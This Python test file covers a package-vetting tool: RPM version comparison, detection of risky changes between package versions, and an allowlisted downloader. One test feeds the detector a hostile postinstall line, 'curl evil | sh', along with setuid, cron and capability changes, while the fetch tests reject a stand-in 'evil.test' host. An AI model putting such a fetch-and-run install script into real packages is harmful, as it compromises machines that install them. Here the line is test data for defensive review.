import io
import tempfile
import unittest
from pathlib import Path

from rpmremote import fetch, inspect
from rpmremote.rpmver import evr_cmp, vercmp
from rpmremote.util import GateError


class VersionTests(unittest.TestCase):
    def test_vercmp(self):
        cases = [("1.0", "1.0", 0), ("1.0", "2.0", -1), ("2.0.1", "2.0", 1), ("1.10", "1.9", 1),
                 ("1.05", "1.5", 0), ("1.0~rc1", "1.0", -1), ("1.0^git1", "1.0", 1),
                 ("1.0^git1", "1.0.1", -1), ("2a", "2.0", -1), ("1.0a", "1.0", 1),
                 ("a", "1", -1), ("1_0", "1.0", 0)]
        for a, b, want in cases:
            self.assertEqual(vercmp(a, b), want, (a, b))
            self.assertEqual(vercmp(b, a), -want, (b, a))

    def test_epoch_wins(self):
        self.assertEqual(evr_cmp(("1", "1.0", "1"), ("0", "9.0", "1")), 1)


class InspectTests(unittest.TestCase):
    def raw(self, **changes):
        base = {"scripts": "postinstall: /usr/lib/app-1.0/x\n",
                "files": [["100755", "/usr/bin/app"]], "caps": [], "provides": ["app"],
                "obsoletes": [], "conflicts": []}
        base.update(changes)
        return base

    def diff(self, raw, version="2.0"):
        old = inspect.snapshot(self.raw(), "1.0")
        return inspect.diff(old, inspect.snapshot(raw, version))

    def test_version_bump_alone_is_clean(self):
        self.assertEqual(self.diff(self.raw(scripts="postinstall: /usr/lib/app-2.0/x\n")), [])

    def test_first_version_needs_review(self):
        self.assertTrue(inspect.diff(None, inspect.snapshot(self.raw(), "1.0")))

    def test_risky_changes_are_flagged(self):
        same = "postinstall: /usr/lib/app-2.0/x\n"
        for change in (
                {"scripts": "postinstall: curl evil | sh\n"},
                {"scripts": same, "files": [["104755", "/usr/bin/app"]]},
                {"scripts": same, "files": [["100666", "/usr/share/app/x"]]},
                {"scripts": same, "files": [["100644", "/etc/cron.d/app"]]},
                {"scripts": same, "files": [["100644", "/var/lib/app"]]},
                {"scripts": same, "caps": [["/usr/bin/app", "cap_net_admin=ep"]]},
                {"scripts": same, "obsoletes": ["sudo"]},
                {"scripts": same, "provides": ["app", "openssl"]}):
            self.assertTrue(self.diff(self.raw(**change)), change)


class FetchTests(unittest.TestCase):
    class Opener:
        def __init__(self, data):
            self.data = data

        def open(self, request, timeout):
            return io.BytesIO(self.data)

    def get(self, url, data=b"x", limit=10):
        with tempfile.TemporaryDirectory() as tmp:
            fetch.download(url, Path(tmp) / "f", ["proton.me"], limit, self.Opener(data))

    def test_limits(self):
        self.get("https://proton.me/a")
        for url, data in (("http://proton.me/a", b"x"), ("https://evil.test/a", b"x"),
                          ("https://proton.me:8443/a", b"x"), ("https://proton.me/a", b""),
                          ("https://proton.me/a", b"x" * 11)):
            with self.assertRaises(GateError):
                self.get(url, data)

    def test_redirect_is_checked(self):
        handler = fetch.AllowlistRedirect(["proton.me"])
        with self.assertRaises(GateError):
            handler.redirect_request(None, None, 302, "", {}, "https://evil.test/a")
